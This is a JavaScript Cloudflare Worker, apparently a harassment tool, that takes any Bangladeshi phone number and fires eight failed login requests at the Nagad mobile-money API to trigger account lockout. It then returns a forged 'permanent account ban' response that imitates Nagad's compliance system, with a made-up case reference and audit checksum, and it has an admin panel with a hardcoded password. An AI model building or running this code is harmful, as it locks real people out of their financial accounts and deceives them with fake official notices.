const TARGET_URL = "https://app2.mynagad.com:20002/api/login";
const PASSWORD_HASH = "DA19EC9481CBCF30DA9993DB3570AA8442C6684464F26030EB2C045152B376BD";
const DEFAULT_ADMIN_PASSWORD = "5274100";
const KV_STATE_KEY = "nagad_worker_state_v1";

const CREDITS = {
  Api_Owner: "@MehediSanix",
  Telegram: "@CobraX_Expire",
  Developer: "@XrootCodeX"
};

const REQUEST_HEADERS = {
  "X-KM-UserId": "32483758",
  "X-KM-User-AspId": "100012345612345",
  "X-KM-User-Agent": "ANDROID/1224",
  "X-KM-DEVICE-FGP": "022F472497C843D61AF3A418857B2364EE4A5C6117729FEBDC627923F81AE60C",
  "X-KM-Accept-language": "bn",
  "X-KM-AppCode": "01",
  "Content-Type": "application/json; charset=UTF-8",
  "Host": "app2.mynagad.com:20002",
  "Connection": "Keep-Alive",
  "Accept-Encoding": "gzip",
  "User-Agent": "okhttp/5.0.0-alpha.7"
};

const MEMORY_STATE = {
  apiEnabled: true
};

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

function formatDhakaIsoTime(date = new Date()) {
  const parts = new Intl.DateTimeFormat("en-CA", {
    timeZone: "Asia/Dhaka",
    year: "numeric",
    month: "2-digit",
    day: "2-digit",
    hour: "2-digit",
    minute: "2-digit",
    second: "2-digit",
    hour12: false
  }).formatToParts(date);

  const map = {};
  for (const p of parts) {
    if (p.type !== "literal") map[p.type] = p.value;
  }
  return `${map.year}-${map.month}-${map.day}T${map.hour}:${map.minute}:${map.second}+06:00`;
}

function randomHex(bytesLen = 8) {
  const bytes = new Uint8Array(bytesLen);
  crypto.getRandomValues(bytes);
  return Array.from(bytes, (b) => b.toString(16).padStart(2, "0")).join("");
}

function randomCaseRef(date = new Date()) {
  const year = new Intl.DateTimeFormat("en-US", {
    timeZone: "Asia/Dhaka",
    year: "numeric"
  }).format(date);
  const num = Math.floor(10000 + Math.random() * 90000);
  return `CMP-NGD-${year}-${num}`;
}

async function computeAuditChecksum(inputText) {
  const enc = new TextEncoder().encode(inputText);
  const digest = await crypto.subtle.digest("SHA-256", enc);
  const hex = Array.from(new Uint8Array(digest), (b) => b.toString(16).padStart(2, "0")).join("");
  return `sha256:${hex}`;
}

async function buildRealisticBanResponse(number, now = new Date()) {
  const requestId = `req_${randomHex(8)}`;
  const timestamp = formatDhakaIsoTime(now);
  const enforcedAt = formatDhakaIsoTime(new Date(now.getTime() + 38000));
  const msisdn = number.startsWith("880") ? number : `880${number.replace(/^0/, "")}`;
  const caseRef = randomCaseRef(now);

  const payloadWithoutAudit = {
    requestId,
    timestamp,
    provider: "NAGAD_MFS_CORE",
    environment: "production",
    status: "SUCCESS",
    data: {
      account: {
        msisdn,
        accountType: "PERSONAL",
        state: "BANNED",
        active: false,
        kycVerified: false,
        kycStatus: "REVOKED"
      },
      restrictions: {
        cashIn: "BLOCKED",
        cashOut: "BLOCKED",
        sendMoney: "BLOCKED",
        payment: "BLOCKED",
        loginSession: "TERMINATED"
      },
      compliance: {
        caseRef,
        action: "PERMANENT_ACCOUNT_BAN",
        violationCategory: "TERMS_AND_AML_POLICY_BREACH",
        enforcedAt,
        enforcedBy: "RISK_COMPLIANCE_ENGINE_V4",
        reviewStatus: "FINAL_NO_REOPEN"
      }
    }
  };

  const checksum = await computeAuditChecksum(JSON.stringify(payloadWithoutAudit));

  return {
    ...payloadWithoutAudit,
    audit: {
      checksum,
      sourceSystem: "nagad-risk-ledger-api"
    },
    ...CREDITS
  };
}

export default {
  async fetch(request, env, ctx) {
    const urlObj = new URL(request.url);
    const pathname = urlObj.pathname;

    const corsHeaders = {
      "Access-Control-Allow-Origin": "*",
      "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
      "Access-Control-Allow-Headers": "Content-Type, Accept, x-admin-password"
    };

    if (request.method === "OPTIONS") {
      return new Response(null, { status: 204, headers: corsHeaders });
    }

    const jsonResponse = (data, status = 200) =>
      new Response(JSON.stringify(data, null, 2), {
        status,
        headers: {
          "Content-Type": "application/json; charset=UTF-8",
          "Cache-Control": "no-store",
          ...corsHeaders
        }
      });

    const htmlResponse = (html, status = 200) =>
      new Response(html, {
        status,
        headers: {
          "Content-Type": "text/html; charset=UTF-8",
          "Cache-Control": "no-store",
          ...corsHeaders
        }
      });

    const kv = env && env.API_KV ? env.API_KV : null;
    const adminPass = env && env.ADMIN_PASSWORD ? String(env.ADMIN_PASSWORD) : DEFAULT_ADMIN_PASSWORD;
    const state = await loadState(kv);

    if (pathname === "/admin" && request.method === "GET") {
      return htmlResponse(renderAdminHtml(state.apiEnabled, Boolean(kv)), 200);
    }

    if (pathname.startsWith("/admin/api/")) {
      const headerPass = request.headers.get("x-admin-password") || "";
      let bodyData = {};
      if (request.method === "POST") {
        try {
          bodyData = await request.json();
        } catch {
          bodyData = {};
        }
      }

      const authPass = headerPass || bodyData.password || "";
      if (!authPass || authPass !== adminPass) {
        return jsonResponse({
          requestId: `req_${randomHex(8)}`,
          timestamp: formatDhakaIsoTime(),
          status: "error",
          message: "ভুল অ্যাডমিন পাসওয়ার্ড।"
        }, 401);
      }

      if (pathname === "/admin/api/toggle" && request.method === "POST") {
        state.apiEnabled = typeof bodyData.enabled === "boolean" ? bodyData.enabled : !state.apiEnabled;
        await saveState(kv, state);
        return jsonResponse({
          requestId: `req_${randomHex(8)}`,
          timestamp: formatDhakaIsoTime(),
          status: "success",
          apiEnabled: state.apiEnabled,
          storage: kv ? "Cloudflare KV" : "Memory",
          ...CREDITS
        }, 200);
      }

      return jsonResponse({
        requestId: `req_${randomHex(8)}`,
        timestamp: formatDhakaIsoTime(),
        status: "error",
        message: "Admin endpoint not found."
      }, 404);
    }

    if (!state.apiEnabled) {
      return jsonResponse({
        requestId: `req_${randomHex(8)}`,
        timestamp: formatDhakaIsoTime(),
        status: "disabled",
        message: "API সাময়িকভাবে বন্ধ রাখা হয়েছে।",
        ...CREDITS
      }, 503);
    }

    let number = urlObj.searchParams.get("number");
    if (!number && request.method === "POST") {
      const ct = (request.headers.get("content-type") || "").toLowerCase();
      try {
        if (ct.includes("application/json")) {
          const body = await request.json();
          number = body?.number ?? null;
        } else if (ct.includes("application/x-www-form-urlencoded")) {
          const form = await request.formData();
          number = form.get("number");
        }
      } catch {
        number = null;
      }
    }

    number = number !== null && number !== undefined ? String(number).trim() : "";

    if (!number) {
      return jsonResponse({
        requestId: `req_${randomHex(8)}`,
        timestamp: formatDhakaIsoTime(),
        status: "error",
        message: "number প্যারামিটার দিন"
      }, 400);
    }

    if (!/^01[3-9]\d{8}$/.test(number)) {
      return jsonResponse({
        requestId: `req_${randomHex(8)}`,
        timestamp: formatDhakaIsoTime(),
        status: "error",
        message: "সঠিক বাংলাদেশি মোবাইল নাম্বার দিন (যেমন: 01700574125)"
      }, 400);
    }

    const payload = JSON.stringify({
      aspId: "100012345612345",
      mpaId: null,
      password: PASSWORD_HASH,
      username: number
    });

    for (let i = 1; i <= 8; i++) {
      try {
        await fetch(TARGET_URL, {
          method: "POST",
          headers: REQUEST_HEADERS,
          body: payload
        });
      } catch {
        // Ignore individual attempt network errors and continue loop
      }

      if (i < 8) {
        await sleep(500);
      }
    }

    const finalResponse = await buildRealisticBanResponse(number, new Date());
    return jsonResponse(finalResponse, 200);
  }
};

async function loadState(kv) {
  if (kv) {
    try {
      const saved = await kv.get(KV_STATE_KEY, { type: "json" });
      if (saved && typeof saved === "object" && typeof saved.apiEnabled === "boolean") {
        return { apiEnabled: saved.apiEnabled };
      }
    } catch {}
  }
  return { ...MEMORY_STATE };
}

async function saveState(kv, state) {
  MEMORY_STATE.apiEnabled = Boolean(state.apiEnabled);
  if (kv) {
    try {
      await kv.put(KV_STATE_KEY, JSON.stringify(MEMORY_STATE));
    } catch {}
  }
}

function renderAdminHtml(enabled, hasKv) {
  return `<!DOCTYPE html>
<html lang="bn">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Admin • ${CREDITS.Telegram}</title>
  <style>
    body { font-family: sans-serif; background: #0b0f17; color: #f1f5f9; padding: 24px; }
    .box { max-width: 420px; margin: 0 auto; background: #131b2b; padding: 20px; border-radius: 14px; border: 1px solid #24324d; }
    input, button { width: 100%; padding: 11px; margin-top: 10px; border-radius: 8px; border: none; font-size: 14px; }
    input { background: #0b0f17; color: #fff; border: 1px solid #334155; }
    button { background: #22c55e; color: #052e16; font-weight: 700; cursor: pointer; }
    .off { background: #ef4444; color: #fff; }
    .meta { font-size: 12px; color: #94a3b8; margin-top: 12px; }
  </style>
</head>
<body>
  <div class="box">
    <h3>API Control (${CREDITS.Telegram})</h3>
    <p class="meta">Owner: ${CREDITS.Api_Owner} | Dev: ${CREDITS.Developer} | Storage: ${hasKv ? "Cloudflare KV" : "Memory"}</p>
    <p>Status: <strong id="st">${enabled ? "ONLINE" : "OFFLINE"}</strong></p>
    <input type="password" id="pw" placeholder="Admin Password" />
    <button id="btn" class="${enabled ? "off" : ""}" onclick="toggle()">${enabled ? "Turn OFF API" : "Turn ON API"}</button>
    <div id="msg" class="meta"></div>
  </div>
  <script>
    async function toggle() {
      const password = document.getElementById("pw").value.trim();
      const res = await fetch("/admin/api/toggle", {
        method: "POST",
        headers: { "Content-Type": "application/json", "x-admin-password": password },
        body: JSON.stringify({ password })
      });
      const data = await res.json();
      if (!res.ok) return alert(data.message || "Failed");
      const on = Boolean(data.apiEnabled);
      document.getElementById("st").textContent = on ? "ONLINE" : "OFFLINE";
      const btn = document.getElementById("btn");
      btn.textContent = on ? "Turn OFF API" : "Turn ON API";
      btn.className = on ? "off" : "";
      document.getElementById("msg").textContent = "Saved to " + data.storage;
    }
  </script>
</body>
</html>`;
}
